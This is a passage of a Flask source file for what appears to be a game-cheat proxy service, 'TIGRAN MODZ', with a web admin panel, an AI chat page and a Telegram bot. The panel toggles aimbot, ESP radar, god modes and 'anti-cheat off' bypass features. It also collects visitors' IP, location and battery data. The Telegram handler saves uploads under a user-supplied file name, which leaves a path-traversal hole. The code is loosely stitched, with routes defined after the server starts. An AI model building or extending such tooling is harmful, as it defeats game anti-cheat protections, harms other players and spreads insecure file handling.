<div class="control" onclick="toggle('auto_aim_pro')"><div class="icon"><i class="fa-solid fa-crosshairs"></i></div><div class="info"><div class="name">AUTO AIM PRO</div><div class="desc">УМНОЕ НАВЕДЕНИЕ</div></div><div class="sw" id="sw_auto_aim_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('hit_show_pro')"><div class="icon"><i class="fa-solid fa-bullseye"></i></div><div class="info"><div class="name">HIT SHOW PRO</div><div class="desc">ЭФФЕКТЫ x99</div></div><div class="sw" id="sw_hit_show_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('hitmarker_pro')"><div class="icon"><i class="fa-solid fa-bolt"></i></div><div class="info"><div class="name">HITMARKER PRO</div><div class="desc">ПОКАЗ УРОНА</div></div><div class="sw" id="sw_hitmarker_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('vehicle_god')"><div class="icon"><i class="fa-solid fa-car-side"></i></div><div class="info"><div class="name">VEHICLE GOD</div><div class="desc">МАШИНА БЕЗ УРОНА</div></div><div class="sw" id="sw_vehicle_god"><div class="th"></div></div></div>
</div>

<div class="section-title">🎨 VISUAL & UI</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('full_visual_pro')"><div class="icon"><i class="fa-solid fa-eye"></i></div><div class="info"><div class="name">FULL VISUAL PRO</div><div class="desc">ЧИСТЫЙ ВИЗУАЛ</div></div><div class="sw" id="sw_full_visual_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('fast_ui_pro')"><div class="icon"><i class="fa-solid fa-gauge-high"></i></div><div class="info"><div class="name">FAST UI PRO</div><div class="desc">БЫСТРЫЙ ИНТЕРФЕЙС</div></div><div class="sw" id="sw_fast_ui_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('view_distance_pro')"><div class="icon"><i class="fa-solid fa-binoculars"></i></div><div class="info"><div class="name">VIEW DISTANCE</div><div class="desc">ДАЛЬНОСТЬ 9999</div></div><div class="sw" id="sw_view_distance_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('photo_mode_pro')"><div class="icon"><i class="fa-solid fa-camera"></i></div><div class="info"><div class="name">PHOTO MODE PRO</div><div class="desc">РАСШИРЕННОЕ ФОТО</div></div><div class="sw" id="sw_photo_mode_pro"><div class="th"></div></div></div>
</div>

<div class="section-title">🎬 MISC</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('replay_pro')"><div class="icon"><i class="fa-solid fa-film"></i></div><div class="info"><div class="name">REPLAY PRO</div><div class="desc">РАСШИРЕННЫЙ РЕПЛЕЙ</div></div><div class="sw" id="sw_replay_pro"><div class="th"></div></div></div>
</div>

<div class="section-title">🛡 BYPASS / ANTI-BAN</div>
<div class="controls fade-in">
<div class="control" onclick="toggle('bypass_pro')"><div class="icon"><i class="fa-solid fa-shield-halved"></i></div><div class="info"><div class="name">BYPASS PRO</div><div class="desc">ADVANCED ANTI-CHEAT OFF</div></div><div class="sw" id="sw_bypass_pro"><div class="th"></div></div></div>
<div class="control" onclick="toggle('bypass_v1')"><div class="icon"><i class="fa-solid fa-shield"></i></div><div class="info"><div class="name">BYPASS BASIC</div><div class="desc">CLASSIC ANTI-BAN</div></div><div class="sw" id="sw_bypass_v1"><div class="th"></div></div></div>
<div class="control" onclick="toggle('fast_switch_pro')"><div class="icon"><i class="fa-solid fa-gun"></i></div><div class="info"><div class="name">FAST SWITCH</div><div class="desc">INSTANT SWAP</div></div><div class="sw" id="sw_fast_switch_pro"><div class="th"></div></div></div>
</div>

</section></main>
<div id="toast"></div>
<script>""" + NEON_JS + """
const names={
  hs_neck:'HS PESCOÇO',hs_chest:'HS PEITO',high_sensi:'SENSI ALTA',
  aim_pro:'AIM PRO',headshot_pro:'HEADSHOT PRO',no_recoil_pro:'NO RECOIL',ballistic_pro:'BALLISTIC PRO',
  speed_run:'SPEED RUN',high_jump:'HIGH JUMP',sprint_combo:'SPRINT COMBO',swim_pro:'SWIM PRO',fly_glide_pro:'FLY GLIDE',
  backjump_v1:'BACKJUMP',zig_zag_move:'ZIG ZAG',vehicle_pro_v3:'VEHICLE PRO',
  hp_ap_max:'HP + AP MAX',loot_master:'LOOT MASTER',loot_mega:'LOOT MEGA',instant_use:'INSTANT USE',
  esp_radar:'ESP + RADAR',mega_radar:'MEGA RADAR',hint_master:'HINT MASTER',loud_enemy:'LOUD ENEMY',
  full_bright_pro:'FULL BRIGHT',wide_fov:'WIDE FOV',no_camera_shake:'NO CAM SHAKE',hud_names_pro:'HUD NAMES PRO',
  quiet_self:'QUIET SELF',anim_speed_pro:'ANIM SPEED PRO',
  bypass_pro:'BYPASS PRO',bypass_v1:'BYPASS BASIC',fast_switch_pro:'FAST SWITCH',
  emote_master:'EMOTE MASTER',silent_self:'SILENT SELF',aware_enemy:'AWARE ENEMY',ui_audio_pro:'UI AUDIO PRO',
  uav_super:'UAV SUPER',map_marker_pro:'MAP MARKER PRO',multi_ping_pro:'MULTI PING PRO',spectator_pro:'SPECTATOR PRO',
  jumppad_god:'JUMPPAD GOD',glider_pro:'GLIDER PRO',movement_master_pro:'MOVEMENT MASTER',gameplay_extra:'GAMEPLAY EXTRA',
  auto_aim_pro:'AUTO AIM PRO',hit_show_pro:'HIT SHOW PRO',hitmarker_pro:'HITMARKER PRO',vehicle_god:'VEHICLE GOD',
  full_visual_pro:'FULL VISUAL',fast_ui_pro:'FAST UI PRO',view_distance_pro:'VIEW DISTANCE',photo_mode_pro:'PHOTO MODE',
  replay_pro:'REPLAY PRO'
};
function toast(m){const t_=document.getElementById('toast');t_.textContent=m;t_.classList.add('show');clearTimeout(t_._t);t_._t=setTimeout(()=>t_.classList.remove('show'),2000)}
fetch('/api/ip/check').then(r=>r.json()).then(d=>{
  document.getElementById('ipDisplay').textContent=d.ip||'N/A';
  if(d.key)document.getElementById('keyDisplay').textContent=d.key;
});
fetch('/api/user/info').then(r=>r.json()).then(d=>{
  document.getElementById('uCountry').textContent=(d.country||'—')+(d.country_code?' ('+d.country_code+')':'');
  document.getElementById('uCity').textContent=d.city||'—';
  if(d.timezone){function tick(){try{const n=new Date();document.getElementById('uTime').textContent=n.toLocaleTimeString('ru-RU',{timeZone:d.timezone,hour12:false});document.getElementById('uDate').textContent=n.toLocaleDateString('ru-RU',{timeZone:d.timezone,day:'2-digit',month:'short'})}catch(e){}}tick();setInterval(tick,1000)}
  if(d.weather){document.getElementById('uWeather').textContent=(d.weather.temp||'?')+'°C';document.getElementById('uDayNight').textContent=d.weather.is_day?'☀ DAY':'🌙 NIGHT'}
});
(function(){const ua=navigator.userAgent;let os='';if(/Android/i.test(ua))os='Android';else if(/iPhone|iPad/i.test(ua))os='iOS';else if(/Windows/i.test(ua))os='Windows';else if(/Mac/i.test(ua))os='macOS';else if(/Linux/i.test(ua))os='Linux';let br='Browser';if(/Chrome/i.test(ua)&&!/Edg/i.test(ua))br='Chrome';else if(/Firefox/i.test(ua))br='Firefox';else if(/Safari/i.test(ua))br='Safari';document.getElementById('uDevice').textContent=os+' · '+br;if(navigator.getBattery){navigator.getBattery().then(b=>{function u(){document.getElementById('uBattery').textContent=Math.round(b.level*100)+'%'+(b.charging?' ⚡':'')}u();b.addEventListener('levelchange',u)})}})();

const map={
  hs_neck:'HS_NECK',hs_chest:'HS_CHEST',high_sensi:'HIGH_SENSI',
  aim_pro:'AIM_PRO',headshot_pro:'HEADSHOT_PRO',no_recoil_pro:'NO_RECOIL_PRO',ballistic_pro:'BALLISTIC_PRO',
  speed_run:'SPEED_RUN',high_jump:'HIGH_JUMP',sprint_combo:'SPRINT_COMBO',swim_pro:'SWIM_PRO',fly_glide_pro:'FLY_GLIDE_PRO',
  backjump_v1:'BACKJUMPV1',zig_zag_move:'ZIG_ZAG_MOVE',vehicle_pro_v3:'VEHICLE_PRO_V3',
  hp_ap_max:'HP_AP_MAX',loot_master:'LOOT_MASTER',loot_mega:'LOOT_MEGA',instant_use:'INSTANT_USE',
  esp_radar:'ESP_RADAR',mega_radar:'MEGA_RADAR',hint_master:'HINT_MASTER',loud_enemy:'LOUD_ENEMY',
  full_bright_pro:'FULL_BRIGHT_PRO',wide_fov:'WIDE_FOV',no_camera_shake:'NO_CAMERA_SHAKE',hud_names_pro:'HUD_NAMES_PRO',
  quiet_self:'QUIET_SELF',anim_speed_pro:'ANIM_SPEED_PRO',
  bypass_pro:'BYPASS_PRO',bypass_v1:'BYPASSV1',fast_switch_pro:'FAST_SWITCH_PRO',
  emote_master:'EMOTE_MASTER',silent_self:'SILENT_SELF',aware_enemy:'AWARE_ENEMY',uav_super:'UAV_SUPER',
  spectator_pro:'SPECTATOR_PRO',jumppad_god:'JUMPPAD_GOD',glider_pro:'GLIDER_PRO',photo_mode_pro:'PHOTO_MODE_PRO',
  auto_aim_pro:'AUTO_AIM_PRO',vehicle_god:'VEHICLE_GOD',hit_show_pro:'HIT_SHOW_PRO',multi_ping_pro:'MULTI_PING_PRO',
  movement_master_pro:'MOVEMENT_MASTER_PRO',replay_pro:'REPLAY_PRO',view_distance_pro:'VIEW_DISTANCE_PRO',
  ui_audio_pro:'UI_AUDIO_PRO',hitmarker_pro:'HITMARKER_PRO',map_marker_pro:'MAP_MARKER_PRO',
  full_visual_pro:'FULL_VISUAL_PRO',fast_ui_pro:'FAST_UI_PRO',gameplay_extra:'GAMEPLAY_EXTRA'
};

fetch('/api/status').then(r=>r.json()).then(d=>{
  const c=d.config||{};
  Object.keys(map).forEach(f=>{const el=document.getElementById('sw_'+f);if(el)el.className='sw'+(c[map[f]]?' on':'')});
});

function toggle(feature){
  const el=document.getElementById('sw_'+feature);
  if(!el)return;
  const val=!el.classList.contains('on');
  el.className='sw'+(val?' on':'');
  fetch('/api/toggle',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({feature,value:val})})
    .then(r=>r.json())
    .then(d=>{if(d.success){toast((names[feature]||feature)+' '+(val?'ON':'OFF'));if(val)playSuccess()}else throw Error()})
    .catch(()=>{el.className='sw'+(!val?' on':'');toast('ERROR');playError()});
}

function comboOn(){
  toast('🚀 ВКЛЮЧАЮ ВСЁ...');
  fetch('/api/toggle_all',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({value:true})})
    .then(r=>r.json()).then(d=>{
      Object.keys(map).forEach(f=>{const el=document.getElementById('sw_'+f);if(el)el.className='sw on'});
      toast('🚀 ВСЁ ВКЛЮЧЕНО');playSuccess();
    });
}
function comboOff(){
  toast('⛔ ВЫКЛЮЧАЮ ВСЁ...');
  fetch('/api/toggle_all',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({value:false})})
    .then(r=>r.json()).then(d=>{
      Object.keys(map).forEach(f=>{const el=document.getElementById('sw_'+f);if(el)el.className='sw'});
      toast('⛔ ВСЁ ВЫКЛЮЧЕНО');playError();
    });
}
function savePreset(){
  const name=prompt('Название пресета:');
  if(!name)return;
  fetch('/api/preset/save',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({name})})
    .then(r=>r.json()).then(d=>{if(d.success){toast('💾 Пресет сохранён: '+name);playSuccess()}else{toast('ERROR');playError()}});
}
function loadPreset(){
  const name=prompt('Имя пресета:');
  if(!name)return;
  fetch('/api/preset/load',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({name})})
    .then(r=>r.json()).then(d=>{
      if(d.success){
        const c=d.config||{};
        Object.keys(map).forEach(f=>{const el=document.getElementById('sw_'+f);if(el)el.className='sw'+(c[map[f]]?' on':'')});
        toast('📂 Загружен: '+name);playSuccess();
      }else{toast('❌ Не найден');playError()}
    });
}
function loadPresetList(){
  fetch('/api/preset/list').then(r=>r.json()).then(d=>{
    const list=d.presets||[];
    if(!list.length){toast('Пресетов нет');return}
    alert('Пресеты:\\n'+list.join('\\n'));
  });
}
</script></body></html>"""

AI_PAGE = """<!doctype html>
<html lang="ru"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>TIGRAN AI</title>
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css">
<style>""" + NEON_CSS + """
.aigrid{position:relative;z-index:2;display:grid;grid-template-columns:290px 1fr;height:100vh;overflow:hidden}
.aiside{background:rgba(10,5,20,.85);border-right:1px solid var(--line);display:flex;flex-direction:column;padding:14px;overflow:hidden}
.ailogo{display:flex;align-items:center;gap:10px;padding:8px 10px 14px;font-weight:900;letter-spacing:2px;font-size:15px;border-bottom:1px solid var(--line)}
.ailogo i{color:var(--p3)}
.actions{display:flex;gap:6px;margin-top:12px}
.actions button{flex:1;padding:11px 6px;border-radius:10px;border:1px solid var(--line);background:rgba(20,10,30,.6);color:#c8b9d0;cursor:none;font:700 9px monospace}
.actions button.primary{background:linear-gradient(135deg,var(--p1),var(--p3));color:#fff;border:0}
.chatlist{flex:1;overflow-y:auto;margin-top:12px;display:flex;flex-direction:column;gap:3px}
.chatitem{display:flex;align-items:center;gap:8px;padding:10px 11px;border-radius:10px;color:#c8b9d0;font-size:12px;cursor:none;border:1px solid transparent}
.chatitem.active{background:linear-gradient(90deg,rgba(255,45,149,.2),transparent);border-color:rgba(255,45,149,.4);color:#fff}
.chatitem .ttl{flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.chatitem .del{color:#ff8e8e;padding:2px}
.aibottom{padding-top:10px;border-top:1px solid var(--line);display:flex;gap:6px}
.aibottom a,.aibottom button{flex:1;text-align:center;padding:9px 6px;border-radius:10px;background:rgba(34,211,238,.1);border:1px solid rgba(34,211,238,.3);color:#8ff0ff;font:700 9px monospace;text-decoration:none;cursor:none}
.aimain{display:flex;flex-direction:column;height:100vh}
.aihead{padding:12px 20px;border-bottom:1px solid var(--line);display:flex;justify-content:space-between;align-items:center;gap:10px;flex-wrap:wrap}
.aihead .ttl{font:800 13px monospace;color:#fff;display:flex;align-items:center;gap:8px}
.aihead select,.aihead button{padding:7px 11px;border-radius:9px;border:1px solid var(--line);background:rgba(20,10,30,.7);color:#c8b9d0;font:700 10px monospace;cursor:none}
.msgs{flex:1;overflow-y:auto;padding:24px 5% 100px;display:flex;flex-direction:column;gap:16px}
.msg{display:flex;gap:12px;max-width:880px;width:100%;margin:0 auto}
.msg.u{flex-direction:row-reverse}
.msg .av{width:34px;height:34px;border-radius:50%;display:grid;place-items:center;font-size:12px;flex-shrink:0;font-weight:900}
.msg.u .av{background:linear-gradient(135deg,var(--p1),var(--p2));color:#fff}
.msg.a .av{background:linear-gradient(135deg,var(--p3),var(--p2));color:#fff}
.msg .bub{padding:12px 15px;border-radius:16px;line-height:1.6;font-size:14px;word-wrap:break-word;max-width:100%}
.msg.u .bub{background:linear-gradient(135deg,rgba(255,45,149,.18),rgba(168,85,247,.12));border:1px solid rgba(255,45,149,.4);color:#fff}
.msg.a .bub{background:rgba(20,10,30,.7);border:1px solid var(--line);color:#e8dff0}
.msg.a .bub code{background:rgba(34,211,238,.12);padding:2px 6px;border-radius:4px;font:12px monospace;color:#8ff0ff}
.typing i{display:inline-block;width:7px;height:7px;border-radius:50%;background:var(--p3);animation:blink 1.2s infinite;margin:0 2px}
.typing i:nth-child(2){animation-delay:.2s}.typing i:nth-child(3){animation-delay:.4s}
@keyframes blink{0%,60%,100%{opacity:.3}30%{opacity:1}}
.aiinput{padding:10px 16px 14px;border-top:1px solid var(--line)}
.aiinput .box{display:flex;gap:8px;max-width:880px;margin:0 auto;background:rgba(5,3,10,.8);border:1px solid var(--line);border-radius:16px;padding:6px}
.aiinput textarea{flex:1;background:transparent;border:0;color:#fff;outline:none;font:14px inherit;padding:10px;resize:none;max-height:180px}
.aiinput .btns{display:flex;gap:4px}
.aiinput .btns button{width:40px;height:40px;border-radius:11px;border:0;cursor:none;font-size:14px;color:#fff}
.aiinput .send{background:linear-gradient(135deg,var(--p1),var(--p3))}
.empty{display:flex;flex-direction:column;align-items:center;justify-content:center;height:100%;text-align:center;color:var(--muted);gap:14px;padding:30px}
.empty h2{font-size:34px;background:linear-gradient(90deg,var(--p1),var(--p2),var(--p3));-webkit-background-clip:text;background-clip:text;color:transparent}
.empty .chips{display:flex;flex-wrap:wrap;gap:8px;justify-content:center;margin-top:14px}
.empty .chip{padding:9px 14px;border-radius:999px;background:rgba(20,10,30,.7);border:1px solid var(--line);color:#c8b9d0;cursor:none}
@media(max-width:820px){.aigrid{grid-template-columns:1fr}.aiside{position:fixed;left:0;top:0;bottom:0;width:290px;transform:translateX(-100%);z-index:999}.aiside.open{transform:translateX(0)}.msgs{padding:16px 12px 90px}}
</style></head><body>
<canvas id="neonBg"></canvas><div id="neonCursor"></div><button id="muteBtn">🔊</button>
<div class="aigrid">
<aside class="aiside" id="aiside">
  <div class="ailogo"><i class="fa-solid fa-robot"></i> TIGRAN AI</div>
  <div class="actions">
    <button class="primary" onclick="newChat()">+ NEW</button>
    <button onclick="exportChats()">EXPORT</button>
    <button onclick="document.getElementById('imp').click()">IMPORT</button>
    <input type="file" id="imp" accept=".json" style="display:none" onchange="importChats(event)">
  </div>
  <div class="chatlist" id="chatlist"></div>
  <div class="aibottom">
    <a href="/dashboard">← PANEL</a>
    <button onclick="clearAll()">CLEAR</button>
  </div>
</aside>
<section class="aimain">
  <header class="aihead">
    <div class="ttl"><i class="fa-solid fa-comments"></i> Chat</div>
    <div style="display:flex;gap:6px">
      <select id="modelSel" onchange="save()">
        <option value="gpt-4o-mini">gpt-4o-mini</option>
        <option value="gpt-4o">gpt-4o</option>
        <option value="gpt-3.5-turbo">gpt-3.5-turbo</option>
      </select>
    </div>
  </header>
  <div class="msgs" id="msgs"></div>
  <div class="aiinput">
    <div class="box">
      <textarea id="ta" placeholder="Type message..." rows="1"></textarea>
      <div class="btns"><button class="send" onclick="sendMsg()">▶</button></div>
    </div>
  </div>
</section>
</div>
<script>""" + NEON_JS + """
const LS='tigran_ai_v2';
let state=JSON.parse(localStorage.getItem(LS)||'null')||{chats:[],activeId:null,model:'gpt-4o-mini'};
function save(){state.model=document.getElementById('modelSel').value;localStorage.setItem(LS,JSON.stringify(state))}
function uid(){return Date.now().toString(36)+Math.random().toString(36).slice(2,6)}
function active(){return state.chats.find(c=>c.id===state.activeId)}
function escapeHtml(s){return String(s).replace(/[&<>"]/g,m=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[m]))}
function newChat(){const c={id:uid(),title:'New chat',msgs:[],created:Date.now()};state.chats.unshift(c);state.activeId=c.id;save();renderList();renderMsgs();document.getElementById('aiside')?.classList.remove('open')}
function selectChat(id){state.activeId=id;save();renderList();renderMsgs()}
function delChat(e,id){e.stopPropagation();if(!confirm('Delete?'))return;state.chats=state.chats.filter(c=>c.id!==id);if(state.activeId===id){state.activeId=state.chats[0]?.id||null;if(!state.activeId)return newChat()}save();renderList();renderMsgs()}
function clearAll(){if(!confirm('Delete ALL?'))return;state.chats=[];state.activeId=null;save();newChat()}
function exportChats(){const blob=new Blob([JSON.stringify(state,null,2)],{type:'application/json'});const url=URL.createObjectURL(blob);const a=document.createElement('a');a.href=url;a.download='tigran_chats.json';a.click()}
function importChats(e){const f=e.target.files[0];if(!f)return;const r=new FileReader();r.onload=()=>{try{const d=JSON.parse(r.result);if(d.chats){state.chats=[...d.chats,...state.chats];save();renderList();alert('OK')}}catch(err){alert('Err')}};r.readAsText(f);e.target.value=''}
function renderList(){const el=document.getElementById('chatlist');if(!state.chats.length){el.innerHTML='<div style="color:#6b5a70;font:11px monospace;padding:10px;text-align:center">Empty</div>';return}el.innerHTML=state.chats.map(c=>'<div class="chatitem'+(c.id===state.activeId?' active':'')+'" onclick="selectChat(\\''+c.id+'\\')"><span class="ttl">'+escapeHtml(c.title)+'</span><i class="fa-solid fa-trash del" onclick="delChat(event,\\''+c.id+'\\')"></i></div>').join('')}
function fmt(t){let s=escapeHtml(t);s=s.replace(/```([\\s\\S]*?)```/g,(m,c)=>'<pre><code>'+c+'</code></pre>');s=s.replace(/`([^`]+)`/g,'<code>$1</code>');s=s.replace(/\\*\\*([^*]+)\\*\\*/g,'<b>$1</b>');s=s.replace(/\\n/g,'<br>');return s}
function renderMsgs(){const box=document.getElementById('msgs');const c=active();if(!c||!c.msgs.length){box.innerHTML='<div class="empty"><h2>TIGRAN AI</h2><p>Ask anything.</p><div class="chips"><button class="chip" onclick="quick(\\'Hi!\\')">Hi</button><button class="chip" onclick="quick(\\'Write Python function\\')">Code</button></div></div>';return}box.innerHTML=c.msgs.map(m=>{if(m.role==='user')return '<div class="msg u"><div class="av">U</div><div class="bub">'+escapeHtml(m.content).replace(/\\n/g,'<br>')+'</div></div>';return '<div class="msg a"><div class="av">AI</div><div class="bub">'+fmt(m.content)+'</div></div>'}).join('');box.scrollTop=box.scrollHeight}
async function sendMsg(){const ta=document.getElementById('ta');const text=ta.value.trim();if(!text)return;if(!active())newChat();const c=active();c.msgs.push({role:'user',content:text});if(c.msgs.filter(m=>m.role==='user').length===1)c.title=text.slice(0,42);ta.value='';save();renderList();renderMsgs();await callAI(c)}
async function callAI(c){const box=document.getElementById('msgs');box.insertAdjacentHTML('beforeend','<div class="msg a" id="typing"><div class="av">AI</div><div class="bub"><span class="typing"><i></i><i></i><i></i></span></div></div>');box.scrollTop=box.scrollHeight;try{const r=await fetch('/api/ai/chat',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({message:c.msgs[c.msgs.length-1].content,history:c.msgs.slice(0,-1),model:state.model})});const d=await r.json();document.getElementById('typing')?.remove();if(d.reply){c.msgs.push({role:'assistant',content:d.reply});save();renderMsgs();playSuccess()}else{c.msgs.push({role:'assistant',content:'⚠ '+(d.error||'Err')});save();renderMsgs()}}catch(e){document.getElementById('typing')?.remove();c.msgs.push({role:'assistant',content:'⚠ Error'});save();renderMsgs()}}
function quick(t){document.getElementById('ta').value=t;sendMsg()}
document.getElementById('ta').addEventListener('keydown',e=>{if(e.key==='Enter'&&!e.shiftKey){e.preventDefault();sendMsg()}});
document.getElementById('modelSel').value=state.model;
if(!state.chats.length)newChat();else{if(!state.activeId||!state.chats.find(c=>c.id===state.activeId))state.activeId=state.chats[0].id;renderList();renderMsgs()}
</script></body></html>"""


# ==================== MAIN ====================
def get_public_ip():
    try:
        return requests.get('https://api.ipify.org', timeout=5).text.strip()
    except:
        try:
            return requests.get('https://icanhazip.com', timeout=5).text.strip()
        except:
            return "N/A"


if TELEGRAM_BOT_TOKEN:
    threading.Thread(target=tg_polling, daemon=True).start()
    threading.Thread(target=tg_auto_delete_expired, daemon=True).start()
    threading.Thread(target=tg_daily_report_scheduler, daemon=True).start()
    threading.Thread(target=tg_scheduler_loop, daemon=True).start()
    threading.Thread(target=tg_reminder_scheduler, daemon=True).start()
    threading.Thread(target=tg_achievements_checker, daemon=True).start()



@app.route("/mods")
def route_mods():
    from flask import send_from_directory
    return send_from_directory("static/pages", "mods.html")

@app.route("/panel")
def route_panel():
    from flask import send_from_directory
    return send_from_directory("static/pages", "panel.html")

@app.route("/playstore")
def route_playstore():
    from flask import send_from_directory
    return send_from_directory("static/pages", "playstore.html")

@app.route("/getkey")
def route_getkey():
    from flask import send_from_directory
    return send_from_directory("static/pages", "getkey.html")

@app.route("/admin_keys")
def route_admin_keys():
    from flask import send_from_directory
    return send_from_directory("static/pages", "admin_keys.html")

sync_persistent_admins()

@app.route('/api/version')
def api_version():
    return {
        'commit': os.environ.get('RAILWAY_GIT_COMMIT_SHA', 'unknown'),
        'has_ai_mode_route': any('/api/ai/mode' in str(r) for r in app.url_map.iter_rules()),
        'routes_count': len(list(app.url_map.iter_rules())),
    }

@app.route('/api/ai/mode', methods=['POST'])
def api_ai_mode():
    data = request.get_json(silent=True) or {}
    mode = data.get('mode', 'openai')
    client_ip = get_client_ip()
    if mode not in AI_MODES_AVAILABLE:
        return jsonify({'error': f'Unknown mode: {mode}'}), 400
    _ai_mode_memory[client_ip] = mode
    return jsonify({'success': True, 'mode': mode})

@app.route('/api/ai/mode', methods=['GET'])
def api_ai_mode_get():
    client_ip = get_client_ip()
    return jsonify({'mode': _ai_mode_memory.get(client_ip, AI_MODE_DEFAULT),
                    'available': AI_MODES_AVAILABLE})


# ==================== AI MODE SWITCH ====================
def handle_mode_command(text, chat_id):
    parts = text.strip().split()
    if len(parts) < 2:
        tg_send(chat_id, "Использование: /mode openai | deepseek")
        return True
    mode = parts[1].strip().lower()
    if mode in ("openai", "deepseek"):
        _ai_mode_memory[str(chat_id)] = mode
        tg_send(chat_id, f"✅ Режим AI переключён на: {mode}")
    else:
        tg_send(chat_id, "❌ Доступно: openai, deepseek")
    return True

if __name__ == "__main__":
    if not user_configs and not generated_keys:
        load_data()
    port = int(os.environ.get('PORT', 10000))
    print("\n" + "="*50)
    print("  TIGRAN MODZ PROXY ADMIN PANEL")
    print("="*50)
    print(f"  Porta: {port}")
    print(f"  Admin: /Po7eO")
    print(f"  Lang: {_current_lang}")
    print(f"  Modules: {len(DEFAULT_CONFIG)}")
    print(f"  UI Config keys: {len(DEFAULT_UI_CONFIG)}")
    print(f"  Bot token: {'SET' if TELEGRAM_BOT_TOKEN else 'MISSING'}")
    print(f"  AI key: {'SET' if OPENAI_API_KEY else 'MISSING'}")
    print("="*50 + "\n")
    app.run(host="0.0.0.0", port=port, debug=False, threaded=True)


# ==================== TELEGRAM DOCUMENT HANDLER ====================
def handle_telegram_document(message, chat_id):
    """Вызывать из polling при message.document."""
    doc = message.get('document') if isinstance(message, dict) else None
    if not doc:
        return None
    file_name = doc.get('file_name', 'file')
    file_size = doc.get('file_size', 0)
    file_id = doc.get('file_id')
    if file_size > ai_engine.MAX_FILE_SIZE:
        tg_send(chat_id, f"❌ Файл слишком большой ({file_size // 1024 // 1024} МБ). Лимит 20 МБ.")
        return None
    # Скачиваем через getFile
    file_info = tg_api('getFile', {'file_id': file_id})
    if not file_info or not file_info.get('ok'):
        tg_send(chat_id, "❌ Не удалось получить файл.")
        return None
    file_path = file_info['result']['file_path']
    url = f"https://api.telegram.org/file/bot{TELEGRAM_BOT_TOKEN}/{file_path}"
    local_path = os.path.join('/tmp', file_name)
    try:
        r = requests.get(url, timeout=60)
        with open(local_path, 'wb') as f:
            f.write(r.content)
    except Exception as e:
        tg_send(chat_id, f"❌ Ошибка скачивания: {e}")
        return None
    code = process_uploaded_file(local_path, file_name, chat_id)
    tg_send(chat_id, f"✅ Файл загружен в контекст ({len(code)} символов). Напиши вопрос.")
    return code


